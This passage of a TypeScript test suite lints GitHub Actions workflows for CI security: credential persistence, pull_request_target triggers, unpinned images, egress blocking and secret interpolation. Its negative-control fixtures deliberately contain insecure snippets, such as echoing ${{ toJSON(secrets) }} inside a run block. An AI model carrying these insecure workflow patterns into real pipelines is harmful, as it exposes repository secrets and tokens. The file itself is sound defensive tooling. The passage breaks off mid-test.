      offenders.push(...checkoutOffenders(file, read(file)))
    }

    expect(offenders, offenders.join('\n')).toEqual([])
  })

  it('negative control: checkout guard catches named steps without persist-credentials: false', () => {
    const bad = [
      'jobs:',
      '  build:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - name: Checkout without with',
      '        uses: actions/checkout@v7.0.1',
      '      - name: Checkout with fetch-depth only',
      '        uses: actions/checkout@v7.0.1',
      '        with:',
      '          fetch-depth: 0',
      '      - name: Checkout with persist-credentials true',
      '        uses: actions/checkout@v7.0.1',
      '        with:',
      '          persist-credentials: true',
    ].join('\n')

    expect(checkoutOffenders('synthetic.yml', bad)).toEqual([
      'synthetic.yml:6 checkout without persist-credentials: false',
      'synthetic.yml:8 checkout without persist-credentials: false',
      'synthetic.yml:12 checkout without persist-credentials: false',
    ])

    const good = [
      'jobs:',
      '  build:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - name: Named hardened checkout',
      '        uses: actions/checkout@v7.0.1',
      '        with:',
      '          persist-credentials: false',
      '      - uses: actions/checkout@v7.0.1',
      '        with:',
      '          persist-credentials: false',
    ].join('\n')

    expect(checkoutOffenders('synthetic.yml', good)).toEqual([])
  })

  /**
   * Every `pnpm <script>` a workflow invokes must exist in the package.json it
   * resolves against.
   *
   * This is the cheap half of a real failure mode: a script renamed in package.json
   * breaks CI at the step that runs it, which is minutes into a run and after a push,
   * rather than here in milliseconds. It also catches the reverse — a workflow step
   * copied between files that references a script the target package does not have.
   */
  it('only invokes pnpm scripts that exist', async () => {
    // pnpm's own subcommands, which are not package scripts.
    const BUILTINS = new Set([
      'install',
      'exec',
      'add',
      'remove',
      'update',
      'dlx',
      'why',
      'store',
      'config',
      'list',
      'audit',
      'publish',
      'pack',
      'link',
      'prune',
      'rebuild',
      'run',
    ])

    const scriptsOf = (pkgJsonPath: string): Set<string> => {
      if (!existsSync(pkgJsonPath)) return new Set()
      const pkg = JSON.parse(readFileSync(pkgJsonPath, 'utf8')) as {
        scripts?: Record<string, string>
      }
      return new Set(Object.keys(pkg.scripts ?? {}))
    }

    const rootScripts = scriptsOf(join(REPO_ROOT, 'package.json'))

    // name -> scripts, for every workspace package.
    const byName = new Map<string, Set<string>>()
    for (const dir of ['apps', 'packages', 'tools']) {
      const base = join(REPO_ROOT, dir)
      if (!existsSync(base)) continue
      for (const entry of await readdir(base)) {
        const p = join(base, entry, 'package.json')
        if (!existsSync(p)) continue
        const pkg = JSON.parse(readFileSync(p, 'utf8')) as { name?: string }
        if (pkg.name) byName.set(pkg.name, scriptsOf(p))
      }
    }

    const offenders: string[] = []
    const invocation =
      /\bpnpm\s+(?:(?:--filter|-F)\s+(\S+)\s+)?(?:(-r|--recursive)\s+)?(?:run\s+)?([a-z][\w:.-]*)/g

    for (const file of await workflowFiles()) {
      for (const { line, number } of shellLines(read(file))) {
        if (line.trim().startsWith('#')) continue
        for (const m of line.matchAll(invocation)) {
          const filter = m[1]
          const script = m[3]!
          if (BUILTINS.has(script)) continue

          const available = filter ? byName.get(filter) : rootScripts
          if (!available) {
            offenders.push(`${file}:${number} --filter ${filter} is not a workspace package`)
            continue
          }
          if (!available.has(script)) {
            offenders.push(
              `${file}:${number} pnpm ${filter ? `--filter ${filter} ` : ''}${script} — no such script`,
            )
          }
        }
      }
    }

    expect(offenders, offenders.join('\n')).toEqual([])
  })

  /**
   * Every job must cap its own runtime.
   *
   * NOT A HYPOTHETICAL HERE. ci.yml's own comment records run 31091024563, where the
   * Playwright browser install — a step measured at 49 seconds on a healthy runner —
   * ran for 30+ MINUTES before the run was cancelled by hand. GitHub Actions reported
   * no incident. Without `timeout-minutes` a hung job runs to the platform default of
   * SIX HOURS, and on a private repo those are billed minutes.
   *
   * The second reason is the one that matters more: `concurrency.cancel-in-progress`
   * means a hung run on `main` holds the slot, so the deploy of the fix queues behind
   * the hang. A capped job fails, and a failure is visible; a hang is not.
   */
  it('caps every job with timeout-minutes', async () => {
    const offenders: string[] = []

    for (const file of await workflowFiles()) {
      for (const job of jobsWithoutTimeout(read(file))) {
        offenders.push(`${file}: job "${job}" has no timeout-minutes`)
      }
    }

    expect(
      offenders,
      'A job with no timeout-minutes runs to the 6-hour platform default when it hangs.\n' +
        `${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('the timeout check can actually fail (negative control)', () => {
    const missing = `
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo hi
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: echo hi
`
    // Proves the parser distinguishes the two rather than returning [] for everything —
    // the failure mode that would make the assertion above decorative. `build` lacks a
    // timeout and is reported; `test` has one and is not.
    expect(jobsWithoutTimeout(missing)).toEqual(['build'])

    const fixed = missing.replace(
      '  build:\n    runs-on: ubuntu-latest\n',
      '  build:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n',
    )
    expect(fixed, 'the replacement must actually have changed the source').not.toBe(missing)
    expect(jobsWithoutTimeout(fixed)).toEqual([])
  })

  /**
   * `pull_request_target` runs with the BASE repository's token and secrets while
   * checking out a fork's code. It is the single most exploited GitHub Actions
   * misconfiguration, and its danger is entirely invisible in the diff that adds it —
   * the workflow simply starts working for fork PRs, which is usually why someone
   * reached for it.
   *
   * There is no legitimate use for it here: this repo takes no fork contributions and
   * `ci.yml` already handles `pull_request` correctly.
   */
  it('uses no pull_request_target trigger', async () => {
    const offenders: string[] = []

    for (const file of await workflowFiles()) {
      offenders.push(...pullRequestTargetOffenders(file, read(file)))
    }

    expect(
      offenders,
      'pull_request_target runs untrusted fork code with write-scoped secrets. Use ' +
        `pull_request.\n${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('negative control: pull_request_target guard catches scalar, sequence, and mapping forms and ignores comments and pull_request', () => {
    const scalarBad = ['name: Scalar', 'on: pull_request_target', 'jobs: {}'].join('\n')
    expect(pullRequestTargetOffenders('scalar.yml', scalarBad)).toEqual(['scalar.yml:2'])

    const flowSeqBad = ['name: FlowSeq', 'on: [push, pull_request_target]', 'jobs: {}'].join('\n')
    expect(pullRequestTargetOffenders('flow-seq.yml', flowSeqBad)).toEqual(['flow-seq.yml:2'])

    const blockSeqBad = [
      'name: BlockSeq',
      'on:',
      '  - push',
      '  - pull_request_target',
      'jobs: {}',
    ].join('\n')
    expect(pullRequestTargetOffenders('block-seq.yml', blockSeqBad)).toEqual(['block-seq.yml:4'])

    const flowMapBad = [
      'name: FlowMap',
      'on: { push: {}, pull_request_target: {} }',
      'jobs: {}',
    ].join('\n')
    expect(pullRequestTargetOffenders('flow-map.yml', flowMapBad)).toEqual(['flow-map.yml:2'])

    const blockMapBad = [
      'name: BlockMap',
      'on:',
      '  push:',
      '    branches: [main]',
      '  pull_request_target:',
      '    types: [opened]',
      'jobs: {}',
    ].join('\n')
    expect(pullRequestTargetOffenders('block-map.yml', blockMapBad)).toEqual(['block-map.yml:5'])

    const good = [
      'name: Safe',
      '# Never use pull_request_target here',
      'on:',
      '  # pull_request_target: commented out',
      '  pull_request:',
      '    branches: [main]',
      'jobs: {}',
    ].join('\n')
    expect(pullRequestTargetOffenders('safe.yml', good)).toEqual([])

    const goodScalar = ['name: SafeScalar', 'on: pull_request', 'jobs: {}'].join('\n')
    expect(pullRequestTargetOffenders('safe-scalar.yml', goodScalar)).toEqual([])

    const goodSeq = ['name: SafeSeq', 'on: [push, pull_request]', 'jobs: {}'].join('\n')
    expect(pullRequestTargetOffenders('safe-seq.yml', goodSeq)).toEqual([])
  })

  /**
   * `ubuntu-latest` is a label GitHub MOVES, not an image. It moves from Ubuntu 24.04
   * to 26.04 "gradually between October 19 and November 19, 2026" (GitHub changelog,
   * 2026-09-17), with tools "updated, and in some cases removed". A moving label means
   * the machine under every deploy, backup and alert changes on GitHub's date, one
   * random run at a time, with nothing in this repository changed. Every job therefore
   * names its image, and a move to a new one is a reviewed, tested PR.
   */
  /**
   * Every job that can host it runs the StepSecurity Harden-Runner network guard FIRST
   * (owner decision 2026-09-29: watch mode everywhere, then block on every job that
   * holds a production password). First, because it can only see traffic that starts
   * after it: a step above it — an install, a checkout — could reach anywhere unrecorded.
   * Its reports are what the block-mode allow-list is built from.
   */
  it('runs the network guard as the first step of every job that can host it', async () => {
    const offenders: string[] = []
    for (const file of await workflowFiles()) {
      for (const job of jobsWithoutNetworkGuard(read(file))) offenders.push(`${file} → ${job}`)
    }
    expect(
      offenders,
      'These jobs do not start with step-security/harden-runner. Add it as step 1 (see any ' +
        `other job), or give the job a container, which it cannot run in.\n${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('negative control: the network-guard rule fires on a missing or late guard, not on a container job', () => {
    const source = [
      'jobs:',
      '  guarded:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - name: Network guard (Harden-Runner, watch mode)',
      '        uses: step-security/harden-runner@e14015d583714f6e62063499dc959a02595150a1 # v2.21.1',
      '      - run: echo ok',
      '  late:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - run: curl https://example.com',
      '      - uses: step-security/harden-runner@e14015d583714f6e62063499dc959a02595150a1 # v2.21.1',
      '  missing:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - run: echo no guard',
      '  boxed:',
      '    runs-on: ubuntu-26.04',
      '    container:',
      '      image: example/image:1',
      '    steps:',
      '      - run: echo in a container',
    ].join('\n')
    expect(jobsWithoutNetworkGuard(source)).toEqual(['late', 'missing'])
  })

  it('runs the network guard in block mode with allowed-endpoints on every production and privileged write job', async () => {
    // OpenSSF Scorecard queries external grading APIs and holds no repository write or release
    // signing rights (`id-token: write` is used only to publish report-only scores to scorecard.dev).
    const BLOCK_MODE_EXCLUDED = new Map<string, ReadonlySet<string>>([
      ['security-scans.yml', new Set(['scorecard'])],
    ])
    const offenders: string[] = []
    let checked = 0

    for (const file of await workflowFiles()) {
      const result = productionJobsWithoutBlockMode(read(file), BLOCK_MODE_EXCLUDED.get(file))
      checked += result.checked
      for (const problem of result.offenders) offenders.push(`${file} → ${problem}`)
    }

    expect(
      checked,
      'expected at least eight block-mode jobs (six production jobs plus ci.yml attest-release and refresh-skills.yml refresh)',
    ).toBeGreaterThanOrEqual(8)
    expect(
      offenders,
      'Every non-container job declaring `environment: production` or granting `contents: write`, ' +
        '`attestations: write`, or `id-token: write` must run Harden-Runner with ' +
        '`egress-policy: block` and at least one host in `allowed-endpoints` ' +
        `(using \`>-\` when folded).\n${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('negative control: the block-mode rule rejects audit mode or missing allowed-endpoints on production and privileged write jobs, while allowing non-privileged audit jobs and documented exclusions', () => {
    const source = [
      'jobs:',
      '  prod-ok-scalar:',
      '    runs-on: ubuntu-26.04',
      '    environment: production',
      '    steps:',
      '      - name: Network guard (Harden-Runner, BLOCK mode)',
      '        uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: block',
      '          allowed-endpoints: >-',
      '            github.com:443',
      '            api.cloudflare.com:443',
      '  prod-ok-mapping:',
      '    runs-on: ubuntu-26.04',
      '    environment:',
      '      name: production',
      '      url: https://wear-run.com',
      '    steps:',
      '      - uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: block',
      '          allowed-endpoints: api.cloudflare.com:443',
      '  prod-audit:',
      '    runs-on: ubuntu-26.04',
      '    environment: production',
      '    steps:',
      '      - name: Network guard (Harden-Runner, watch mode)',
      '        uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: audit',
      '          # egress-policy: block',
      '          # allowed-endpoints: >-',
      '          #   github.com:443',
      '  prod-no-endpoints:',
      '    runs-on: ubuntu-26.04',
      '    environment: { name: production }',
      '    steps:',
      '      - uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: block',
      '  prod-empty-endpoints:',
      '    runs-on: ubuntu-26.04',
      '    environment: production',
      '    steps:',
      '      - uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: block',
      '          allowed-endpoints: >-',
      '      - run: echo hi',
      '  prod-trailing-newline:',
      '    runs-on: ubuntu-26.04',
      '    environment: production',
      '    steps:',
      '      - uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: block',
      '          allowed-endpoints: >',
      '            github.com:443',
      '  prod-container:',
      '    runs-on: ubuntu-26.04',
      '    environment: production',
      '    container:',
      '      image: example/image:1',
      '    steps:',
      '      - run: echo in a container',
      '  write-contents-ok:',
      '    runs-on: ubuntu-26.04',
      '    permissions:',
      '      contents: write',
      '    steps:',
      '      - uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: block',
      '          allowed-endpoints: >-',
      '            github.com:443',
      '  write-contents-audit:',
      '    runs-on: ubuntu-26.04',
      '    permissions:',
      '      contents: write # push branch',
      '    steps:',
      '      - uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: audit',
      '  write-attestations-no-endpoints:',
      '    runs-on: ubuntu-26.04',
      '    permissions:',
      '      attestations: write',
      '    steps:',
      '      - uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: block',
      '  write-id-token-audit:',
      '    runs-on: ubuntu-26.04',
      '    permissions: { id-token: write }',
      '    steps:',
      '      - uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: audit',
      '  excluded-scorecard:',
      '    runs-on: ubuntu-26.04',
      '    permissions:',
      '      id-token: write',
      '    steps:',
      '      - uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: audit',
      '  non-prod-audit:',
      '    runs-on: ubuntu-26.04',
      '    permissions:',
      '      contents: read',
      '      # contents: write',
      '    steps:',
      '      - name: Network guard (Harden-Runner, watch mode)',
      '        uses: step-security/harden-runner@v2.23.0',
      '        with:',
      '          egress-policy: audit',
      '      - uses: example/action@v1.0.0',
      '        with:',
      '          environment: production',
    ].join('\n')

    const result = productionJobsWithoutBlockMode(source, new Set(['excluded-scorecard']))
    expect(result.checked).toBe(10)
    expect(result.offenders).toEqual([
      'prod-audit: egress-policy is not block',
      'prod-no-endpoints: missing allowed-endpoints',
      'prod-empty-endpoints: allowed-endpoints has no host:port entries',
      'prod-trailing-newline: allowed-endpoints must use >- (found >)',
      'write-contents-audit: egress-policy is not block',
      'write-attestations-no-endpoints: missing allowed-endpoints',
      'write-id-token-audit: egress-policy is not block',
    ])
  })

  it('names a fixed runner image, never a moving *-latest label', async () => {
    const offenders: string[] = []
    for (const file of await workflowFiles()) {
      for (const line of floatingRunnerLabels(read(file))) offenders.push(`${file}:${line}`)
    }
    expect(
      offenders,
      'runs-on names a *-latest label, which GitHub moves to a new OS on its own ' +
        `schedule. Name the image (e.g. ubuntu-26.04).\n${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('negative control: the runner-label rule fires on ubuntu-latest and not on a comment', () => {
    const floating = [
      'jobs:',
      '  a:',
      '    # was runs-on: ubuntu-latest until the move',
      '    runs-on: ubuntu-latest',
      '  b:',
      '    runs-on: [macos-latest]',
      '  c:',
      '    runs-on: ubuntu-26.04',
    ].join('\n')
    expect(floatingRunnerLabels(floating)).toEqual([4, 6])
    expect(
      floatingRunnerLabels(floating.replace(/ubuntu-latest|macos-latest/g, 'ubuntu-26.04')),
    ).toEqual([])
  })

  /**
   * A secret interpolated into a `run:` block is pasted into the shell before the
   * shell sees it, so it lands in `set -x` output, in an error message that echoes the
   * command, and in any process listing. Passing it via `env:` and referencing `"$VAR"`
   * keeps it out of the command line entirely — which is what every deploy step in
   * this repo already does. This pins that rather than relying on it continuing.
   *
   * Same mechanism as the `github.event.*` rule above; different blast radius.
   */
  it('never interpolates a secret inside a run: block', async () => {
    const offenders: string[] = []

    for (const file of await workflowFiles()) {
      offenders.push(...secretInterpolationOffenders(file, read(file)))
    }

    expect(
      offenders,
      'Secrets must reach a run: block through env:, never by interpolation — an ' +
        `interpolated secret appears in the command line.\n${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('the secret-interpolation check can actually fail (negative control)', () => {
    const bad = [
      'jobs:',
      '  deploy:',
      '    steps:',
      `      - run: echo "\${{ secrets.TOKEN }}"`,
      '      - name: block literal variants',
      '        run: |',
      `          # debug \${{ secrets.TOKEN }}`,
      `          echo "\${{ secrets['TOKEN'] }}"`,
      `          echo "\${{ secrets["TOKEN"] }}"`,
      `          echo "\${{ format('{0}', secrets.TOKEN) }}"`,
      `          echo "\${{ toJSON(secrets) }}"`,
      '      - name: folded scalar',
      '        run: >-',
      `          echo "\${{`,
      `          secrets.FOLDED_TOKEN }}"`,
    ].join('\n')

    expect(secretInterpolationOffenders('synthetic.yml', bad)).toEqual([
      `synthetic.yml:4 -> echo "\${{ secrets.TOKEN }}"`,
      `synthetic.yml:7 -> # debug \${{ secrets.TOKEN }}`,
      `synthetic.yml:8 -> echo "\${{ secrets['TOKEN'] }}"`,
      `synthetic.yml:9 -> echo "\${{ secrets["TOKEN"] }}"`,
      `synthetic.yml:10 -> echo "\${{ format('{0}', secrets.TOKEN) }}"`,
      `synthetic.yml:11 -> echo "\${{ toJSON(secrets) }}"`,
      `synthetic.yml:13 -> echo "\${{ secrets.FOLDED_TOKEN }}"`,
    ])

    const good = [
      'jobs:',
      '  deploy:',
      '    steps:',
      '      - env:',
      `          TOKEN: \${{ secrets.TOKEN }}`,
      '        run: echo "$TOKEN"',
      '      - uses: actions/github-script@v8.0.0',
      '        with:',
      `          github-token: \${{ secrets.GITHUB_TOKEN }}`,
      '      - name: safe property on another context',
      '        run: |',
      `          echo "\${{ needs.secrets.result }}"`,
    ].join('\n')

    // The safe forms must NOT trip it, or the rule would be unfollowable.
    expect(secretInterpolationOffenders('synthetic.yml', good)).toEqual([])
  })

  /**
   * NINTH RULE, added 2026-08-20 with the first container job.
   *
   * `artwork` stopped installing Chromium through apt and now runs inside
   * `mcr.microsoft.com/playwright:v1.62.1-noble`, which SHIPS the browsers. The image
   * supplies them; `@playwright/test` drives them. If the two drift, nothing fails at
   * lint or typecheck — it fails at RUNTIME, on whichever unrelated PR happens to bump
   * the package, with `browser not found at /ms-playwright/...`. That is an expensive
   * place to learn about a version bump, and it is exactly the shape of the
   * `apps/shrink/container` lockfile trap: two files that must agree, with no tooling
   * that makes them.
   *
   * A TAG AND A DIGEST since 2026-09-29 (owner decision). Until then it was the tag
   * alone, deliberately: `.github/dependabot.yml` declared no docker ecosystem (its one
   * `docker` block, since 2026-10-03, covers apps/shrink/Dockerfile and not this file), so a
   * digest pin would go stale in silence. That reasoning holds for the digest and the
   * tag alike — nothing refreshes either, and a Playwright bump here is always made by
   * hand — while a tag can be REPUBLISHED under the same name and a digest cannot. So
   * the bump that edits the tag re-reads the digest (`docker-content-digest` of the
   * manifest index, which covers amd64 and arm64), and the rule below refuses an image
   * without one. zizmor's `unpinned-images` asks the same.
   */
  it('pins every Playwright container image to the declared @playwright/test version', async () => {
    const declared = new Set<string>()
    for (const pkg of ['apps/viewer/package.json', 'tools/asset-pipeline/package.json']) {
      const json = JSON.parse(readFileSync(join(REPO_ROOT, pkg), 'utf8'))
      const version =
        json.devDependencies?.['@playwright/test'] ?? json.dependencies?.['@playwright/test']
      if (version) declared.add(String(version).replace(/^[^\d]*/, ''))
    }

    // dependencyPolicy.test.ts already forbids two workspaces declaring different
    // versions of a shared dependency, so this is a set of one. Assert it rather than
    // assume it: if that ever changes, "the declared version" stops meaning anything
    // and this gate must be rewritten, not silently pick whichever came first.
    expect([...declared], 'workspaces disagree on @playwright/test').toHaveLength(1)
    const expected = [...declared][0]

    const offenders: string[] = []
    let declaredImages = 0
    // ⚠️ THE PIN LIVES IN THE WORKFLOWS AGAIN, as it did before 2026-09-08. CI ran on a
    // self-hosted runner for one day, and during that day the pin lived in that runner's
    // Dockerfile because no job declared `container:`. Both the runner and its Dockerfile
    // are gone; the browser jobs declare `container:` once more, so this reads workflows.
    const sources: { name: string; source: string }[] = (await workflowFiles()).map((f) => ({
      name: f,
      source: read(f),
    }))
    for (const { name: file, source } of sources) {
      for (const found of playwrightImageVersions(source)) {
        declaredImages++
        if (found !== expected)
          offenders.push(`${file}: Playwright image v${found} != @playwright/test ${expected}`)
      }
      for (const ref of playwrightImagesWithoutDigest(source)) {
        offenders.push(`${file}: Playwright image ${ref} has no @sha256: digest`)
      }
    }

    // ⚠️ FINDING NOTHING IS A FAILURE, NOT A PASS, AND IT MUST BE CHECKED PER FILE.
    //
    // The first version of this asserted only that the TOTAL was non-zero, and that was
    // provably too weak: dropping ci.yml's images still left `deploy-shrink.yml`'s own
    // `container:` to satisfy the count, so the sabotage passed 25/25. ci.yml's two
    // browser jobs — `e2e` and `artwork` — are what get browsers from the image, so the
    // count is asserted against that file by name rather than against the total.
    const ciImages = playwrightImageVersions(read('ci.yml'))
    expect(
      ciImages,
      'ci.yml declares no Playwright `container:` image on `e2e` and `artwork`. Those two\n' +
        'jobs install NO browsers and NO node of their own — the container IS their\n' +
        'toolchain — so losing the block means both fail at runtime with\n' +
        '"browser not found at /ms-playwright/...". If the pin moved, point this rule at\n' +
        'its new home; do not delete the check.',
    ).toHaveLength(2)

    expect(
      declaredImages,
      'No Playwright image version found in any workflow.\n' +
        'Either the pin moved again and this rule can no longer see it, or the parser broke.',
    ).toBeGreaterThan(0)

    expect(
      offenders,
      'A Playwright image and @playwright/test have drifted. The image SHIPS the browsers;\n' +
        'a mismatch fails at runtime with "browser not found at /ms-playwright/...".\n' +
        'Bump the image tag AND the package together, and re-read the digest.\n' +
        `${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('the Playwright image check can actually fail (negative control)', () => {
    // Without this the assertion above passes for a repo with no container at all,
    // which is indistinguishable from a parser that returns [] for everything — the
    // failure mode the timeout rule's control was written to catch.
    const drifted = `
jobs:
  artwork:
    container:
      image: mcr.microsoft.com/playwright:v1.60.0-noble
  other:
    runs-on: ubuntu-latest
`
    expect(playwrightImageVersions(drifted)).toEqual(['1.60.0'])
    expect(playwrightImageVersions(drifted.replace('v1.60.0', 'v1.62.1'))).toEqual(['1.62.1'])
    expect(playwrightImageVersions('jobs:\n  a:\n    runs-on: ubuntu-latest\n')).toEqual([])

    // The digest half: a tag alone is reported, the same tag with a digest is not.
    expect(playwrightImagesWithoutDigest(drifted)).toEqual([
      'mcr.microsoft.com/playwright:v1.60.0-noble',
    ])
    expect(
      playwrightImagesWithoutDigest(
        drifted.replace('v1.60.0-noble', `v1.60.0-noble@sha256:${'a'.repeat(64)}`),
      ),
    ).toEqual([])

    // The Dockerfile form, which is where the pin actually lives since 2026-09-08. Read
    // both ways: a drifted FROM must be SEEN, and a file with no image must yield [] so
    // the caller's non-zero assertion is what catches an inert rule.
    expect(
      playwrightImageVersions('FROM mcr.microsoft.com/playwright:v1.60.0-noble\nUSER pwuser\n'),
    ).toEqual(['1.60.0'])
    expect(
      playwrightImageVersions('FROM mcr.microsoft.com/playwright:v1.62.1-noble\nUSER pwuser\n'),
    ).toEqual(['1.62.1'])
    expect(playwrightImageVersions('FROM node:24-bookworm\nRUN echo hi\n')).toEqual([])
  })
  /**
   * TENTH RULE, added 2026-08-20 when `e2e` was split out of `verify`.
   *
   * A gate that stops gating is this repo's most repeated CI failure: a rename broke a
   * post-deploy gate on 2026-08-15, and again on 2026-08-17. Splitting a job is the
   * same hazard with a different cause — `e2e` was gating because it lived INSIDE
   * `verify`, and the moment it became its own job that stopped being true unless
   * someone remembered `deploy.needs`.
   *
   * So the invariant is stated positively: every job must gate the deploy unless it is
   * on the allow-list below. Adding a job now fails this test until you decide, in
   * writing, which it is.
   *
   * ⚠️ THIS COVERS ONLY HALF THE PROBLEM. The `main` ruleset's required-status-checks
   * list is the other place a gate must be named. `needs:` stops the DEPLOY; the
   * ruleset stops the MERGE.
   *
   * ⚠️ THIS SAID THE RULESET WAS "org configuration this test cannot read" UNTIL
   * 2026-08-30, AND THAT WAS WRONG IN A WAY THAT MATTERED. It is a REPOSITORY
   * ruleset — `gh api repos/hateem2121/RUN-APPAREL-W.D/rulesets/<id>` (the org ruleset
   * 21016174 died with the organisation on 2026-09-02; see .github/CLAUDE.md) returns
   * `"source_type": "Repository"` and its contexts under the ordinary `repo`
   * scope. So the manual check is one command, not an impossibility, and believing
   * otherwise is why it was never made part of the routine.
   *
   * It is automated since 2026-09-24, but NOT here: a unit test must not reach the
   * network. The repo is public, so GitHub's rules-for-a-branch endpoint answers with
   * no admin rights, and .github/workflows/required-checks.yml runs
   * scripts/check-required-checks.mjs on `main` (daily, and after every ci.yml change)
   * to compare the two lists. It runs on main and not on pull requests because a check
   * may join the ruleset only after a workflow on main posts it.
   */
  it('gates the deploy on every job except the declared non-gating ones', async () => {
    // `lighthouse` is deliberately non-gating and ci.yml says why: its category scores
    // swung 0.64/0.88/0.87 across three runs of an identical build, and "a Chrome flake
    // must never block a live release". Anything else added here needs the same kind of
    // written reason beside the job. `deploy-shrink` is a deploy itself, like `deploy`.
    // `attest-release` runs POST-DEPLOY on `refs/heads/main` after `deploy` and
    // `deploy-shrink` complete, publishing SLSA provenance and CycloneDX SBOM attestations
    // from an isolated secret-free job; it cannot gate merges or deploys because it consumes
    // the deployed release digests and must not alter the six required status checks.
    const NON_GATING = new Set(['attest-release', 'deploy', 'deploy-shrink', 'lighthouse'])

    const source = read('ci.yml')
    const gating = gatingJobs(source)
    expect(
      gating.size,
      'no job reachable from deploy.needs — the parser read nothing',
    ).toBeGreaterThan(0)
    const ungated = declaredJobs(source).filter((job) => !NON_GATING.has(job) && !gating.has(job))

    expect(
      ungated,
      'A ci.yml job does not gate the deploy. Add it to `deploy.needs` (or to the needs of\n' +
        "a job the deploy waits for) — AND, if deploy.needs names it, to the `main` ruleset's\n" +
        'required status checks (required-checks.yml reports that half) — or add it to\n' +
        `NON_GATING here with the reason beside the job.\n${ungated.join('\n')}`,
    ).toEqual([])
  })

  it('the deploy-gating check can actually fail (negative control)', () => {
    const source = `
jobs:
  verify:
    runs-on: ubuntu-latest
  e2e:
    runs-on: ubuntu-latest
  lighthouse:
    runs-on: ubuntu-latest
  deploy:
    needs: [verify]
    runs-on: ubuntu-latest
`
    expect(declaredJobs(source)).toEqual(['verify', 'e2e', 'lighthouse', 'deploy'])
    expect([...gatingJobs(source)]).toEqual(['verify'])
    // e2e is ungated and must be reported; lighthouse and deploy are allow-listed.
    const NON_GATING = new Set(['deploy', 'lighthouse'])
    const gating = gatingJobs(source)
    expect(declaredJobs(source).filter((j) => !NON_GATING.has(j) && !gating.has(j))).toEqual([
      'e2e',
    ])
  })

  it('negative control: gating is followed through an aggregator, and an earlier `needs:` is not the deploy’s', () => {
    // The shape ci.yml has since 2026-09-29: a matrix of shards behind an `e2e` job whose
    // OWN flow-style `needs:` sits above `deploy`. The replaced parser returned
    // ['e2e-shard'] here — the first list in the file — and called verify ungated.
    const source = `
jobs:
  verify:
    runs-on: ubuntu-26.04
  e2e-shard:
    runs-on: ubuntu-26.04
  e2e:
    needs: [e2e-shard]
    runs-on: ubuntu-26.04
  orphan:
    runs-on: ubuntu-26.04
  deploy:
    needs:
      - verify
      - e2e
    runs-on: ubuntu-26.04
`
    expect([...gatingJobs(source)].sort()).toEqual(['e2e', 'e2e-shard', 'verify'])
    const NON_GATING = new Set(['deploy', 'lighthouse'])
    const gating = gatingJobs(source)
    expect(declaredJobs(source).filter((j) => !NON_GATING.has(j) && !gating.has(j))).toEqual([
      'orphan',
    ])
  })

  /**
   * ELEVENTH RULE, ADDED 2026-08-30 AFTER THIS SUITE PASSED ON A BROKEN WORKFLOW.
   *
   * Moving two secrets out of a job-level `env:` block deleted the `env:` key and left
   * `GH_TOKEN:` orphaned one level deeper than `timeout-minutes: 10`. That is invalid
   * YAML — a key cannot be nested under a scalar — so GitHub could not parse the file
   * and created a run named after the PATH with no jobs and `conclusion: failure`.
   *
   * ⚠️ NOTHING CAUGHT IT. The other ten rules are line-and-regex based and never parse
   * the document, `biome` does not lint YAML, and the PR's own checks were all green —
   * because a workflow that fails to parse produces its own separate run rather than a
   * check on the pull request. The failure was visible only in the Actions tab, on a
   * workflow nobody was watching, and `diagnostics-digest` is the ONLY thing that reads
   * the Events table. It had already been silently broken once before for the same
   * class of reason (a `permissions:` block missing `contents: read`).
   *
   * A real YAML parser would be the strong fix, but neither `yaml` nor `js-yaml` is a
   * dependency here and adding one for a single test trips the shared-dependency-version
   * gate and the 24h cooldown. This checks the one rule that was actually violated:
   * a key may not be indented deeper than a preceding key that already has a value.
   * Verified against all seven workflows with zero false positives, and against a
   * synthetic orphan which it catches.
   */
  const orphanedKeys = (source: string) => {
    const lines = source.split('\n')
    const bad: { line: number; text: string; after: string }[] = []
    let blockIndent: number | null = null
    let prev: { indent: string; key: string; hasScalar: boolean } | null = null

    lines.forEach((line, i) => {
      // Inside a `run: |` block scalar every deeper line is free text, not YAML.
      if (blockIndent !== null) {
        const ind = line.search(/\S/)
        if (line.trim() === '' || ind > blockIndent) return
        blockIndent = null
      }
      if (line.trim() === '' || /^\s*#/.test(line)) return

      const m = /^(\s*)([\w.<>@$-]+):(\s*)(.*)$/.exec(line)
      if (!m) {
        prev = null
        return
      }
      // Read the groups individually: under `strict`, destructured regex groups are
      // `string | undefined`, and this regex always matches all four when it matches.
      const indent = m[1] ?? ''
      const key = m[2] ?? ''
      const rest = m[4] ?? ''
      if (prev && indent.length > prev.indent.length && prev.hasScalar) {
        bad.push({ line: i + 1, text: line.trim(), after: prev.key })
      }
      const value = rest.trim()
      if (/^[|>]/.test(value)) {
        blockIndent = indent.length
        prev = null
        return
      }
      prev = { indent, key, hasScalar: value !== '' && !value.startsWith('#') }
    })
    return bad
  }

  it('never nests a key under one that already has a value (parse guard)', async () => {
    const files = await workflowFiles()
    const problems: string[] = []
    for (const file of files) {
      for (const b of orphanedKeys(read(file))) {
        problems.push(
